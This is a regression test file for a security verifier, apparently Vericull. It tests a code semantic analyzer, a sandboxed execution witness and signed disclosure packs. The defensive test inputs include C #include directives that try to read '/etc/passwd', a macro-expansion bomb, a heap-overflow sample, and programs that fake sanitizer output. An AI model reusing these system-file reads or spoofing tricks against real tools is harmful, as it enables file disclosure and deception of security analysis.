// SPDX-License-Identifier: MIT OR Apache-2.0
// Copyright (c) 2026 RISCON Co., Ltd. and Vericull Contributors
import assert from "node:assert/strict";
import { execFileSync } from "node:child_process";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import test from "node:test";
import { fileURLToPath } from "node:url";

import { adjudicateV5 } from "../public/scripts/verifier-core-v5.js";

const ROOT = path.resolve(path.dirname(fileURLToPath(import.meta.url)), "..");

function py(code) {
  return execFileSync("python3", ["-I", "-c", `import sys; sys.path.insert(0, ${JSON.stringify(ROOT)}); ${code}`], {
    cwd: ROOT,
    encoding: "utf8",
  }).trim();
}

test("Phase 18 Track 2 semantic analyzer: R1+R2 regression controls (H1/H5/M1/M2/M3/M6/M13/M14/L1/L2)", () => {
  const out = JSON.parse(py(`
import json, tempfile
from pathlib import Path
from unittest import mock
from vericull import semantic as SEM
from vericull.semantic import analyze_semantic, scan_file_semantic, SemanticError

res = {}
# H1: Comment-preceded #include, line-spliced #include, and %:include must all be stripped
r_inc = analyze_semantic('/* c */ #include "/etc/passwd"\\n#in\\\\\\nclude "/etc/passwd"\\n%:include "/etc/hosts"\\nint ok=1;\\n', [{"needle":"root:","must_be_absent":0}], lang="c")
res["inc_stripped_cnt"] = len(r_inc["stripped_host_directives"])
res["inc_matched_root"] = r_inc["all_claims_satisfied"]

# H5 (R2-M1): Linux bwrap argv must include --unshare-all and --ro-bind for ro_dirs
with mock.patch.object(SEM.sys, "platform", "linux"), mock.patch.object(SEM.shutil, "which", return_value="/usr/bin/bwrap"):
    cmd, backend = SEM.build_confined_sandbox_prefix("/tmp/wd", ro_dirs=("/tmp/ro",))
    res["h5_linux_unshare_all"] = ("--unshare-all" in cmd) and ("--ro-bind" in cmd) and ("linux_bwrap_zero_egress_confined" == backend)

# M1: Macro expansion bomb fails closed within streaming budget
bomb = "#define A(x) x x x x x x x x\\n#define B(x) A(A(A(A(x))))\\n#define C(x) B(B(B(x)))\\nint y = C(1);\\n"
try:
    analyze_semantic(bomb, [], lang="c")
    res["bomb_refused"] = False
except SemanticError as e:
    res["bomb_refused"] = "SEMANTIC_E_BUDGET" in str(e) or "SEMANTIC_E_PREPROC" in str(e)

# M2 (R2-M2): Oversized Verilog width AND multibyte UTF-8 > 2 MiB macro expansion refused
try:
    analyze_semantic("module m; wire x = 999999999'h1; endmodule\\n", [], lang="verilog")
    res["vl_huge_width_refused"] = False
except SemanticError as e:
    res["vl_huge_width_refused"] = "SEMANTIC_E_BUDGET" in str(e)

# 3-byte UTF-8 char repeated 10000 times = 30000 bytes per macro; 80 invocations = 2.4 MB UTF-8 (< 1M chars!)
mb_macro = "\\uac00" * 10000
mb_src = "\`define MB " + mb_macro + "\\n" + ("\`MB " * 80) + "\\n"
try:
    SEM._preprocess_verilog(mb_src)
    res["m2_utf8_byte_cap_refused"] = False
except SemanticError as e:
    res["m2_utf8_byte_cap_refused"] = "SEMANTIC_E_BUDGET" in str(e)

# M3 (R2-M3): Discarded pure predicate, inverted polarity, AND 2nd unguarded occurrence of same sink refused
cl = [{"needle":"b[d]=1;","must_be_absent":0},{"needle":"d >= 0 && d < 10","must_be_absent":1}]
bad_helpers = [
    "static int ok(int d){ return 1; }\\nvoid f(int d){ int b[10]; if(ok(d)){ b[d]=1; } }",
    "static int ok(int d){ if(d<0){} return 1; }\\nvoid f(int d){ int b[10]; if(ok(d)){ b[d]=1; } }",
    "static int ok(int d){ return d == d; }\\nvoid f(int d){ int b[10]; if(ok(d)){ b[d]=1; } }",
    "static int ok(int d){ return d < 10 || 1; }\\nvoid f(int d){ int b[10]; if(ok(d)){ b[d]=1; } }",
    "static int ok(int d){ return d >= 0 && d < 10; }\\nvoid f(int d){ int b[10]; if(ok(d)){} b[d]=1; }",
    "static int ok(int d){ return d >= 0 && d < 10; }\\nvoid f(int d){ int b[10]; ok(d); b[d]=1; }",
    "static int is_bad(int d){ return d < 0 || d >= 10; }\\nvoid f(int d){ int b[10]; if(!is_bad(d)) return; b[d]=1; }",
    "static int ok(int d){ return d >= 0 && d < 10; }\\nvoid f(int d){ int b[10]; if(ok(d)){ b[d]=1; } b[d]=1; }",
]
res["m3_all_refused"] = all(not analyze_semantic(s, cl, lang="c")["interprocedural"]["guard_proven"] for s in bad_helpers)

# M13 (R2-M10): Original source byte offsets preserved after unused Verilog define!
vl_def = "\`define UNUSED 12345\\nmodule m; wire [31:0] b = 32'hdead_beef; endmodule\\n"
true_off = vl_def.encode("utf-8").index(b"32'hdead_beef")
r_m13 = analyze_semantic(vl_def, [{"needle":"32'hDEADBEEF","span_start":true_off,"span_end":true_off+13,"must_be_absent":0}], lang="verilog")
res["m13_orig_offset_after_define"] = r_m13["all_claims_satisfied"] and r_m13["claim_results"][0]["offset"] == true_off

# M14 (R2-M11 + R3 nested parens): Parameter-dependent generate (even nested ((PARAM))) emits VERILOG_INCOMPLETE_GENERATE_PRUNE
vl_gen = "module m;\\ngenerate if ((PARAM)) begin : p1\\n  assign ok = 1'b1;\\nend endgenerate\\ngenerate if ((0)) begin : dead\\n  assign dbg_unlock = 1'b1;\\nend endgenerate\\nendmodule\\n"
r_gen = analyze_semantic(vl_gen, [{"needle":"assign dbg_unlock = 1'b1;","must_be_absent":0}], lang="verilog")
res["m14_pruned_and_diag"] = (not r_gen["all_claims_satisfied"]) and any(d["code"] == "VERILOG_INCOMPLETE_GENERATE_PRUNE" for d in r_gen["diagnostics"])

# IEEE-1364 shift width: {1'b1, (4'h8 << 8'd1)} has width 5 and value 5'h10 (NOT 9'h110!)
r_sh = analyze_semantic("module m; wire [4:0] y = {1'b1, (4'h8 << 8'd1)}; endmodule\\n", [{"needle":"5'h10","must_be_absent":0},{"needle":"9'h110","must_be_absent":1}], lang="verilog")
res["ieee1364_shift_width_5h10"] = r_sh["all_claims_satisfied"]

# L1 (R2-L1): YAML plain scalar interior '#', mapping block scalar, AND sequence block scalar '- |'
yaml_src = "color: blue#green\\nnote: |\\n  # literal_in_map\\nitems:\\n  - |\\n    # literal_in_seq\\n# real_comment: hidden\\n"
res["l1_yaml_all"] = (
    analyze_semantic(yaml_src, [{"needle":"blue#green","must_be_absent":0}], lang="yaml")["all_claims_satisfied"]
    and analyze_semantic(yaml_src, [{"needle":"# literal_in_map","must_be_absent":0}], lang="yaml")["all_claims_satisfied"]
    and analyze_semantic(yaml_src, [{"needle":"# literal_in_seq","must_be_absent":0}], lang="yaml")["all_claims_satisfied"]
    and not analyze_semantic(yaml_src, [{"needle":"real_comment: hidden","must_be_absent":0}], lang="yaml")["all_claims_satisfied"]
)

# L2 (R2-L2): C line splice preserves physical line 3; multiline Verilog hazard reports loose operator line 3
with tempfile.TemporaryDirectory() as td:
    cs = Path(td) / "splice.c"
    cs.write_text("int a = 1 + \\\\\\n2;\\nvoid f(char *x, char *y){ strcpy(x, y); }\\n")
    cl_line = scan_file_semantic(cs)["findings"][0]["line"]
    vm = Path(td) / "multi.v"
    vm.write_text("module m(input [31:0] w, output reg u);\\n  always @(*) u = (w == 32'h0\\n    | 32'hdead_beef);\\nendmodule\\n")
    vl_line = scan_file_semantic(vm)["findings"][0]["line"]
    res["l2_c_splice_line_3"] = (cl_line == 3)
    res["l2_vl_op_line_3"] = (vl_line == 3)

print(json.dumps(res))
`));
  assert.equal(out.inc_stripped_cnt, 3);
  assert.equal(out.inc_matched_root, false);
  assert.equal(out.h5_linux_unshare_all, true);
  assert.equal(out.bomb_refused, true);
  assert.equal(out.vl_huge_width_refused, true);
  assert.equal(out.m2_utf8_byte_cap_refused, true);
  assert.equal(out.m3_all_refused, true);
  assert.equal(out.m13_orig_offset_after_define, true);
  assert.equal(out.m14_pruned_and_diag, true);
  assert.equal(out.ieee1364_shift_width_5h10, true);
  assert.equal(out.l1_yaml_all, true);
  assert.equal(out.l2_c_splice_line_3, true);
  assert.equal(out.l2_vl_op_line_3, true);
});

test("Phase 18 execution witness: R2-H1 immutable RO trials, R2-H2 S4 attribution, R2-H3 launcher/cap infra, R2-M4/M5/M6", () => {
  const out = JSON.parse(py(`
import errno, hashlib, json, sys
from vericull import core as K
from vericull import exec_witness as EW

seed = hashlib.sha256(b"p18-r3-test-seed").digest()
pub = K.ed25519_pubkey_from_seed(seed).hex()
bundle = json.load(open("public/data/forensic-dossiers.json"))
vuln_c = '#include <stdlib.h>\\n#include <string.h>\\nint main(void){ char *p=malloc(4); memcpy(p,"12345678",8); free(p); return 0; }\\n'
w = EW.run_c_witness(vuln_c, runs=5, seed32=seed, pub_hex=pub)

# R2-H1: Python script trying to overwrite itself MUST fail (read-only staged dir) and every trial gets fresh empty cwd
self_mut_py = "import errno, os, pathlib, sys\\np = pathlib.Path(__file__)\\ntry:\\n  p.write_text('# mutated')\\n  sys.exit(99)\\nexcept OSError as exc:\\n  if exc.errno not in (errno.EACCES, errno.EPERM, errno.EROFS):\\n    raise\\nif os.path.exists('marker.txt'): sys.exit(98)\\nopen('marker.txt','w').write('x')\\nsys.exit(0)\\n"
w_ro = EW.run_python_witness(self_mut_py, runs=3, seed32=seed, pub_hex=pub)

# R2-H2: (a) SIGABRT + assert -> S3 (NOT S4); (b) fake ASan stderr + exit(77) in C -> differential check caps at S3!
cls_abrt = EW.classify_run_fault(-6, False, b"", b"Assertion failed: x > 0", witness_mode="c_asan_ubsan", s4_attribution_eligible=True)
fake_asan_c = '#include <stdio.h>\\nint main(void){ fprintf(stderr, "ERROR: AddressSanitizer: heap-buffer-overflow\\\\nSUMMARY: AddressSanitizer: heap-buffer-overflow\\\\n"); return 77; }\\n'
w_fake = EW.run_c_witness(fake_asan_c, runs=2, seed32=seed, pub_hex=pub)

# R2-H3: Nonexistent executable -> target_started=False; real target printing "No such file" + exit 127 -> target_started=True!
w_noexec = EW.run_command_witness(["/nonexistent/vericull-missing-bin-xyz"], runs=2, seed32=seed, pub_hex=pub)
w_real127 = EW.run_command_witness(["/bin/sh", "-c", 'echo "No such file or directory" >&2; exit 127'], runs=1, seed32=seed, pub_hex=pub)

# R3: Differential S4 attribution MUST return False when plain baseline times out
sleep_c = "#include <unistd.h>\\nint main(void){ sleep(2); return 0; }\\n"
s4_sleep_elig = EW._check_c_s4_attribution(sleep_c, is_cpp=False, timeout_s=0.3, stdin_bytes=b"")

# R2-H3 + M1: >1 MiB stdout flood -> stdout_truncated=True, infra_error=True, reproduced_fault=False, fault_passes=0!
flood_py = "import sys\\nfor _ in range(400): sys.stdout.write('A'*4096)\\n"
w_flood = EW.run_python_witness(flood_py, runs=1, seed32=seed, pub_hex=pub)
tr_f = w_flood["run_transcripts"][0]

# R2-M4: Linux egress errno helper accepts ENETUNREACH/ECONNREFUSED/EPERM/EACCES, rejects ETIMEDOUT
linux_ok = (
    EW._evaluate_egress_errno("linux", errno.ENETUNREACH) is not None
    and EW._evaluate_egress_errno("linux", errno.ECONNREFUSED) is not None
    and EW._evaluate_egress_errno("linux", errno.EPERM) is not None
    and EW._evaluate_egress_errno("linux", errno.ETIMEDOUT) is None
)

# R2-M5: Shared validator rejects stdout_truncated=True with stdout_bytes=0 AND S4 with wrong exit_code
bad_p = {k: w[k] for k in EW._WITNESS_PAYLOAD_FIELDS}
bad_p["run_transcripts"] = [dict(t) for t in bad_p["run_transcripts"]]
bad_p["run_transcripts"][0]["stdout_truncated"] = True
bad_p["run_transcripts"][0]["stdout_bytes"] = 0
err_trunc, _, _, _ = EW.validate_witness_payload(bad_p)

bad_s4 = {k: w[k] for k in EW._WITNESS_PAYLOAD_FIELDS}
bad_s4["run_transcripts"] = [dict(t) for t in bad_s4["run_transcripts"]]
bad_s4["run_transcripts"][0]["exit_code"] = 1
err_s4_rc, _, _, _ = EW.validate_witness_payload(bad_s4)

# R2-M6: Injected PermissionError at os.killpg boundary MUST fail closed with WITNESS_E_CLEANUP
from unittest import mock as _mock
m6_refused = False
with _mock.patch("os.killpg", side_effect=PermissionError(errno.EPERM, "injected")):
    try:
        EW.run_python_witness("import sys\\nsys.exit(0)\\n", runs=1, seed32=seed, pub_hex=pub)
    except EW.WitnessError as exc:
        m6_refused = "WITNESS_E_CLEANUP" in str(exc)

# H1 + M4: Live confinement probe
probe = EW.verify_sandbox_zero_egress()

# H2: Caller dict subclass tracking accesses
class SpyDict(dict):
    def __init__(self, d): super().__init__(d); self.gets = 0
    def __getitem__(self, k): self.gets += 1; return super().__getitem__(k)
    def get(self, k, default=None): self.gets += 1; return super().get(k, default)
spy = SpyDict(w)
rec = {
    "case_id": "H2-SPY", "file_path": "h.c", "vuln_class": "CWE-122", "source_snippet": vuln_c,
    "claims": [{"needle": 'memcpy(p,"12345678",8);', "span_start": 0, "span_end": 0, "must_be_absent": 0}],
    "repro_passes": 0, "repro_attempts": 0, "has_static_invariant": 0, "stage_mask": 0,
    "telemetry": {"severity": "high", "confidence": 0.9, "sanitizer_log": "ASan", "witness_log": "w", "analysis_text": "h2"},
}
rcpt = EW.issue_v5_receipt_with_witness(rec, bundle["router_model"], bundle["pattern_catalog"], spy, witness_pubkey_hex=pub, receipt_seed32=seed, receipt_pub_hex=pub)

print(json.dumps({
    "probe_ok": probe["zero_egress_verified"] and probe["fs_read_confined_verified"] and probe["fs_write_confined_verified"],
    "r2_h1_ro_and_fresh_dirs_clean": w_ro["fault_passes"] == 0 and all(t["target_started"] for t in w_ro["run_transcripts"]),
    "r2_h2_sigabrt_s3_capped": cls_abrt["stage_level"] == 3 and not cls_abrt["sanitizer_attributed"],
    "r2_h2_fake_asan_s3_capped": w_fake["s4_passes"] == 0 and w_fake["s3_passes"] == 2,
    "r2_h2_real_asan_s4_attributed": w["s4_passes"] == 5 and all(t["sanitizer_attributed"] for t in w["run_transcripts"]),
    "r2_h3_noexec_zero_faults": w_noexec["fault_passes"] == 0 and all((not t["target_started"]) and t["infra_error"] for t in w_noexec["run_transcripts"]),
    "r3_real127_started": w_real127["run_transcripts"][0]["target_started"] and not w_real127["run_transcripts"][0]["infra_error"],
    "r3_sleep_baseline_not_s4_eligible": not s4_sleep_elig,
    "r2_h3_flood_zero_faults": tr_f["stdout_truncated"] and tr_f["stdout_bytes"] == EW.MAX_STREAM_BYTES and tr_f["infra_error"] and not tr_f["reproduced_fault"],
    "r2_m4_linux_errno_ok": linux_ok,
    "r2_m5_trunc_mismatch_refused": bool(err_trunc),
    "r2_m5_s4_rc_mismatch_refused": bool(err_s4_rc),
    "r2_m6_cleanup_eperm_refused": m6_refused,
    "h2_spy_gets": spy.gets,
    "h2_verdict": rcpt["verdict_report"]["verdict_code"],
}))
`));
  assert.equal(out.probe_ok, true);
  assert.equal(out.r2_h1_ro_and_fresh_dirs_clean, true);
  assert.equal(out.r2_h2_sigabrt_s3_capped, true);
  assert.equal(out.r2_h2_fake_asan_s3_capped, true);
  assert.equal(out.r2_h2_real_asan_s4_attributed, true);
  assert.equal(out.r2_h3_noexec_zero_faults, true);
  assert.equal(out.r3_real127_started, true);
  assert.equal(out.r3_sleep_baseline_not_s4_eligible, true);
  assert.equal(out.r2_h3_flood_zero_faults, true);
  assert.equal(out.r2_m4_linux_errno_ok, true);
  assert.equal(out.r2_m5_trunc_mismatch_refused, true);
  assert.equal(out.r2_m5_s4_rc_mismatch_refused, true);
  assert.equal(out.r2_m6_cleanup_eperm_refused, true);
  assert.equal(out.h2_spy_gets, 0);
  assert.equal(out.h2_verdict, "VERIFIED_DETERMINISTIC_IMPACT");
});

test("Phase 18 GBDT v5 + M12 template-disjoint holdout + 0-ULP JS/Python/C11 parity", () => {
  const corp = JSON.parse(fs.readFileSync(path.join(ROOT, "corpus/real-oss-cve-v2.json"), "utf8"));
  const tdCorp = JSON.parse(fs.readFileSync(path.join(ROOT, "corpus/real-oss-cve-v2-template-disjoint.json"), "utf8"));
  const modelV5 = JSON.parse(fs.readFileSync(path.join(ROOT, "native/vericull-gbdt-v5.json"), "utf8"));
  const bundle = JSON.parse(fs.readFileSync(path.join(ROOT, "public/data/forensic-dossiers.json"), "utf8"));

  assert.equal(tdCorp.normalized_template_overlap_with_train, 0);
  assert.equal(modelV5.precommitted_corpus_sha256, corp.corpus_sha256);

  const sampleCase = tdCorp.cases.find((c) => c.label === 1 && c.exec_runtime === "c_asan_ubsan");
  const rec = {
    case_id: sampleCase.case_id, file_path: sampleCase.file_path, vuln_class: sampleCase.cwe_id,
    language: sampleCase.lang_code, source_snippet: sampleCase.source_snippet, claims: sampleCase.claims,
    repro_passes: 5, repro_attempts: 5, s3_passes: 5, s4_passes: 5, has_static_invariant: 1, stage_mask: 0x19,
    telemetry: { severity: "high", confidence: 0.92, sanitizer_log: "ERROR: AddressSanitizer", witness_log: "w", analysis_text: sampleCase.title },
  };
  const mSha = modelV5.model_trees_sha256;
  const cSha = bundle.signing.pattern_catalog_sha256;
  const jsRep = adjudicateV5(rec, modelV5, bundle.pattern_catalog, {
    modelSha256: mSha, catalogSha256: cSha, hasSignedExecWitness: 1, requireSignedWitness: true, witnessDigestSha256: "a".repeat(64),
  });
  const pyOut = JSON.parse(py(`
import json
from vericull import core_v5_adjudicate as A
rec = ${JSON.stringify(rec)}
model = json.load(open("native/vericull-gbdt-v5.json"))
cat = json.load(open("public/data/forensic-dossiers.json"))["pattern_catalog"]
opts = {"model_sha256": ${JSON.stringify(mSha)}, "catalog_sha256": ${JSON.stringify(cSha)}, "has_signed_exec_witness": 1, "require_signed_witness": True, "witness_digest_sha256": "a"*64}
r_py = A.adjudicate_v5(rec, model, cat, **opts)
r_c = A.adjudicate_v5_native(rec, model, cat, **opts)
assert r_py == r_c
print(json.dumps(r_py))
`));
  assert.deepEqual(jsRep, pyOut);
  assert.equal(jsRep.verdict_code, "VERIFIED_DETERMINISTIC_IMPACT");
});

test("Phase 18 CLI & Pack security: R2-H4 verify-pack, R2-M7 dir symlink, R2-M8 pinned corpus, R2-M9 NC-OR-01 small-order, R2-M12 receipt SpyDict, R2-M13 stale dir", () => {
  const td = fs.mkdtempSync(path.join(os.tmpdir(), "vc_p18_cli_r3_"));
  try {
    // R2-M8: doctor verifies independent precommitted corpus pin
    const doc = JSON.parse(execFileSync("python3", ["-B", "-m", "vericull.cli", "doctor", "--json"], { cwd: ROOT, encoding: "utf8" }));
    assert.equal(doc.all_required_ok, true);
    assert.match(doc.checks.find((c) => c.name === "gbdt_v5_router").detail, /pinned corpus 09ddbbf8519d/);

    // R2-M7: directory symlink inside scan root MUST make scan incomplete (exit 3)
    const scanRoot = path.join(td, "scan_root");
    const siblingDir = path.join(td, "sibling_dir");
    fs.mkdirSync(scanRoot);
    fs.mkdirSync(siblingDir);
    fs.writeFileSync(path.join(scanRoot, "ok.py"), "x = 1\n", "utf8");
    fs.writeFileSync(path.join(siblingDir, "ext.py"), "y = 2\n", "utf8");
    fs.symlinkSync(siblingDir, path.join(scanRoot, "linked_sub"));
    let symExit = 0;
    let symOut = "";
    try {
      execFileSync("python3", ["-B", "-m", "vericull.cli", "scan", scanRoot, "--json"], { cwd: ROOT, encoding: "utf8", stdio: "pipe" });
    } catch (e) {
      symExit = e.status;
      symOut = e.stdout.toString();
    }
    assert.equal(symExit, 3, "R2-M7: directory symlink must produce incomplete scan exit 3");
    const symRep = JSON.parse(symOut);
    assert.equal(symRep.scan_complete, false);
    assert.ok(symRep.files_skipped >= 1);

    // R2-M12 + R2-M13 + R2-M9 + R2-H4 via Python API & CLI
    const apiRes = JSON.parse(py(`
import hashlib, json, subprocess, sys, tempfile, time
from pathlib import Path
from vericull import core as K
from vericull import exec_witness as EW
from vericull import cve_pack as PACK

seed = hashlib.sha256(b"p18-pack-r3-seed").digest()
pub = K.ed25519_pubkey_from_seed(seed).hex()
bundle = json.load(open("public/data/forensic-dossiers.json"))
vuln_c = '#include <stdlib.h>\\n#include <string.h>\\nint main(void){ char *p=malloc(4); memcpy(p,"12345678",8); free(p); return 0; }\\n'
w = EW.run_c_witness(vuln_c, runs=5, seed32=seed, pub_hex=pub)
rec = {
    "case_id": "PK-1", "file_path": "v.c", "vuln_class": "CWE-122", "source_snippet": vuln_c,
    "claims": [{"needle": 'memcpy(p,"12345678",8);', "span_start": 0, "span_end": 0, "must_be_absent": 0}],
    "repro_passes": 0, "repro_attempts": 0, "has_static_invariant": 0, "stage_mask": 0,
    "telemetry": {"severity": "high", "confidence": 0.9, "sanitizer_log": "ASan", "witness_log": "w", "analysis_text": "pk"},
}
rcpt = EW.issue_v5_receipt_with_witness(rec, bundle["router_model"], bundle["pattern_catalog"], w, witness_pubkey_hex=pub, receipt_seed32=seed, receipt_pub_hex=pub)

class SpyDict(dict):
    def __init__(self, d): super().__init__(d); self.gets = 0
    def __getitem__(self, k): self.gets += 1; return super().__getitem__(k)
    def get(self, k, default=None): self.gets += 1; return super().get(k, default)

spy_r = SpyDict(rcpt)
spy_w = SpyDict(w)
with tempfile.TemporaryDirectory() as td:
    pdir = Path(td) / "pack1"
    man = PACK.build_cve_disclosure_pack(spy_r, receipt_pubkey_hex=pub, out_dir=pdir, advisory_id="R3-PACK-1", witness=spy_w, pack_seed32=seed, pack_pub_hex=pub)
    # R2-H4: ADVISORY.md recommends independent vericull verify-pack and does NOT embed pack pubkey in verify command
    adv = (pdir / "ADVISORY.md").read_text(encoding="utf-8")
    h4_ok = ("vericull verify-pack" in adv) and (f"--pubkey {pub}" not in adv)
    # R2-M13a: Reusing non-empty pack directory MUST fail closed
    reuse_refused = False
    try:
        PACK.build_cve_disclosure_pack(rcpt, receipt_pubkey_hex=pub, out_dir=pdir, advisory_id="R3-PACK-2")
    except PACK.CvePackError:
        reuse_refused = True
    # R2-M9 (NC-OR-01): Identity small-order pubkey/R (0100..00) MUST be rejected by verify_bundle.py ed25519_verify!
    ns = {}
    exec((pdir / "verify_bundle.py").read_text(encoding="utf-8"), ns)
    id_pt = bytes.fromhex("01" + "00"*31)
    small_order_rejected = (not ns["ed25519_verify"](id_pt, b"msg", id_pt + b"\\x00"*32))
    # R2-H4: Trusted independent verifier passes clean
    ok_v, rc_v, msg_v, _ = PACK.verify_cve_disclosure_pack(pdir, expected_pubkey_hex=pub)
    # R2-M13b: Dropping an extra stale file into pack dir MUST make BOTH verify_cve_disclosure_pack and verify_bundle.py fail!
    (pdir / "stale-old-witness.json").write_text("{}\\n", encoding="utf-8")
    ok_stale, rc_stale, _, _ = PACK.verify_cve_disclosure_pack(pdir, expected_pubkey_hex=pub)
    p_vb_stale = subprocess.run([sys.executable, "-I", str(pdir / "verify_bundle.py"), "--pubkey", pub], capture_output=True, text=True)
    print(json.dumps({
        "r2_m12_receipt_spy_gets": spy_r.gets,
        "r2_m12_witness_spy_gets": spy_w.gets,
        "r2_h4_advisory_trusted_first_step": h4_ok,
        "r2_h4_verify_pack_ok": ok_v and rc_v == 0 and "AUTHENTICATED_AND_VERIFIED" in msg_v,
        "r2_m9_small_order_rejected": small_order_rejected,
        "r2_m13_reuse_dir_refused": reuse_refused,
        "r2_m13_stale_file_refused": (not ok_stale) and rc_stale == 1 and p_vb_stale.returncode == 1,
    }))
`));
    assert.equal(apiRes.r2_m12_receipt_spy_gets, 0, "R2-M12: build_cve_disclosure_pack must NEVER re-read caller receipt after snapshot");
    assert.equal(apiRes.r2_m12_witness_spy_gets, 0, "R2-M12: build_cve_disclosure_pack must NEVER re-read caller witness after snapshot");
    assert.equal(apiRes.r2_h4_advisory_trusted_first_step, true);
    assert.equal(apiRes.r2_h4_verify_pack_ok, true);
    assert.equal(apiRes.r2_m9_small_order_rejected, true);
    assert.equal(apiRes.r2_m13_reuse_dir_refused, true);
    assert.equal(apiRes.r2_m13_stale_file_refused, true);
  } finally {
    fs.rmSync(td, { recursive: true, force: true });
  }
});

test("Phase 18 Review R4 regression suite (R4-H1, R4-H2, R4-M1..M7, R4-L1..L4)", () => {
  const out = JSON.parse(py(`
import errno, hashlib, json, os, stat, subprocess, sys, tempfile
from pathlib import Path
from unittest import mock
from vericull import core as K
from vericull import semantic as SEM
from vericull import exec_witness as EW
from vericull import cve_pack as PACK

seed = hashlib.sha256(b"p18-r4-reg-seed").digest()
pub = K.ed25519_pubkey_from_seed(seed).hex()
res = {}

with tempfile.TemporaryDirectory(prefix="vc_r4_reg_") as td_s:
    td = Path(td_s)

    # R4-H1: Bad shebang AND invalid binary format -> target_started=False, infra_error=True, fault_passes=0
    bad_shebang = td / "bad_shebang.sh"
    bad_shebang.write_text("#!/nonexistent/vericull/interp\\necho hi\\n", encoding="utf-8")
    os.chmod(bad_shebang, 0o755)
    w_sheb = EW.run_command_witness([str(bad_shebang)], runs=1, seed32=seed, pub_hex=pub)
    tr_sheb = w_sheb["run_transcripts"][0]
    res["r4_h1_bad_shebang"] = (not tr_sheb["target_started"]) and tr_sheb["infra_error"] and (not tr_sheb["reproduced_fault"]) and w_sheb["fault_passes"] == 0

    bad_bin = td / "bad_bin"
    bad_bin.write_bytes(b"\\x7fELF\\x00\\x00invalid_macho_payload\\n")
    os.chmod(bad_bin, 0o755)
    w_bin = EW.run_command_witness([str(bad_bin)], runs=1, seed32=seed, pub_hex=pub)
    tr_bin = w_bin["run_transcripts"][0]
    res["r4_h1_invalid_bin"] = (not tr_bin["target_started"]) and tr_bin["infra_error"] and (not tr_bin["reproduced_fault"]) and w_bin["fault_passes"] == 0

    # R4-H2: (a) normalized argv[0]=="vc_target"; (b) fake UBSan stderr+exit(77) capped at S3;
    #        (c) real UBSan triggers OOB callback -> S4!
    argv0_c = '#include <stdio.h>\\n#include <string.h>\\nint main(int argc, char **argv){ return strcmp(argv[0], "vc_target") == 0 ? 0 : 9; }\\n'
    w_a0 = EW.run_c_witness(argv0_c, runs=1, seed32=seed, pub_hex=pub)
    res["r4_h2_argv0_normalized"] = w_a0["fault_passes"] == 0 and w_a0["run_transcripts"][0]["exit_code"] == 0

    # Target tries to spoof UBSan only on measured run (even if s4_attribution_eligible were True, no OOB token -> S3)
    fake_ub_c = '#include <stdio.h>\\nint main(void){ fprintf(stderr, "runtime error: signed integer overflow\\\\nSUMMARY: UndefinedBehaviorSanitizer: undefined-behavior\\\\n"); return 77; }\\n'
    w_fub = EW.run_c_witness(fake_ub_c, runs=1, seed32=seed, pub_hex=pub)
    res["r4_h2_fake_ubsan_capped_s3"] = w_fub["s4_passes"] == 0 and w_fub["s3_passes"] == 1

    cls_no_oob = EW.classify_run_fault(77, False, b"", b"ERROR: AddressSanitizer: heap-buffer-overflow\\n", witness_mode="c_asan_ubsan", s4_attribution_eligible=True, oob_sanitizer_kind=None)
    res["r4_h2_classify_requires_oob"] = cls_no_oob["stage_level"] == 3 and not cls_no_oob["sanitizer_attributed"]

    real_ub_c = '#include <limits.h>\\nvolatile int g = INT_MAX;\\nint main(void){ int x = g + 1; return x == 0 ? 1 : 0; }\\n'
    w_rub = EW.run_c_witness(real_ub_c, runs=2, seed32=seed, pub_hex=pub)
    res["r4_h2_real_ubsan_oob_s4"] = w_rub["s4_passes"] == 2 and all(t["sanitizer_attributed"] and t["sanitizer_kind"] == "UBSan" for t in w_rub["run_transcripts"])

    # R4-M1: Timeout sets infra_error=True, reproduced_fault=False, stage_level=0 AND validator rejects timed_out=True with infra_error=False
    w_to = EW.run_command_witness(["/bin/sleep", "2"], runs=1, timeout_s=0.2, seed32=seed, pub_hex=pub)
    tr_to = w_to["run_transcripts"][0]
    res["r4_m1_timeout_infra"] = tr_to["timed_out"] and tr_to["infra_error"] and (not tr_to["reproduced_fault"]) and tr_to["stage_level"] == 0
    bad_to = {k: w_to[k] for k in EW._WITNESS_PAYLOAD_FIELDS}
    bad_to["run_transcripts"] = [dict(tr_to, infra_error=False)]
    err_to, _, _, _ = EW.validate_witness_payload(bad_to)
    res["r4_m1_validator_rejects_non_infra_timeout"] = bool(err_to)

    # R4-M2: Non-dominating conditional increment does NOT prove guard dominance
    m2_c = "static int ok(int d){ return d >= 0 && d < 10; }\\nvoid f(int d){ int count = 0; if(ok(d)) count++; note(d); }\\n"
    r_m2 = SEM.analyze_semantic(m2_c, [{"needle":"note(d);","must_be_absent":0},{"needle":"d >= 0 && d < 10","must_be_absent":1}], lang="c")
    res["r4_m2_nondom_refused"] = not r_m2["interprocedural"]["guard_proven"]

    # R4-M3: Commented-out generate if (0) does NOT delete live Verilog code
    m3_v = "module m;\\n// generate if (0) begin\\nwire flag;\\n// end endgenerate\\nendmodule\\n"
    r_m3 = SEM.analyze_semantic(m3_v, [{"needle":"wire flag;","must_be_absent":0}], lang="verilog")
    res["r4_m3_comment_gen_safe"] = r_m3["all_claims_satisfied"]

    # R4-M4: Verilog literal claim after macro expansion matches exact original byte span
    m4_v = chr(96) + "define V 12345678\\nmodule m; wire a = " + chr(96) + "V; wire flag; endmodule\\n"
    orig_off = m4_v.encode("utf-8").index(b"wire flag;")
    r_m4 = SEM.analyze_semantic(m4_v, [{"needle":"wire flag;","span_start":orig_off,"span_end":orig_off+10,"must_be_absent":0}], lang="verilog")
    res["r4_m4_macro_orig_span"] = r_m4["all_claims_satisfied"] and r_m4["claim_results"][0]["offset"] == orig_off

    # R4-M5: Mixed sized + unsized arithmetic (4'hf + 1) does NOT fold to false 4'h0
    m5_v = "module m; wire [31:0] y = 4'hf + 1; endmodule\\n"
    r_m5 = SEM.analyze_semantic(m5_v, [{"needle":"4'h0","must_be_absent":0}], lang="verilog")
    res["r4_m5_unsized_add_no_false_fold"] = not r_m5["all_claims_satisfied"]

    # R4-M6: Named FIFO inside scan dir is skipped without hanging (exit 3) AND direct scan_file_semantic raises SemanticError
    fifo_dir = td / "fifo_scan"
    fifo_dir.mkdir()
    (fifo_dir / "good.py").write_text("x = 1\\n", encoding="utf-8")
    fifo_p = fifo_dir / "input.py"
    os.mkfifo(fifo_p)
    fifo_direct_refused = False
    try:
        SEM.scan_file_semantic(fifo_p)
    except SEM.SemanticError as e:
        fifo_direct_refused = "SEMANTIC_E_FILE" in str(e)
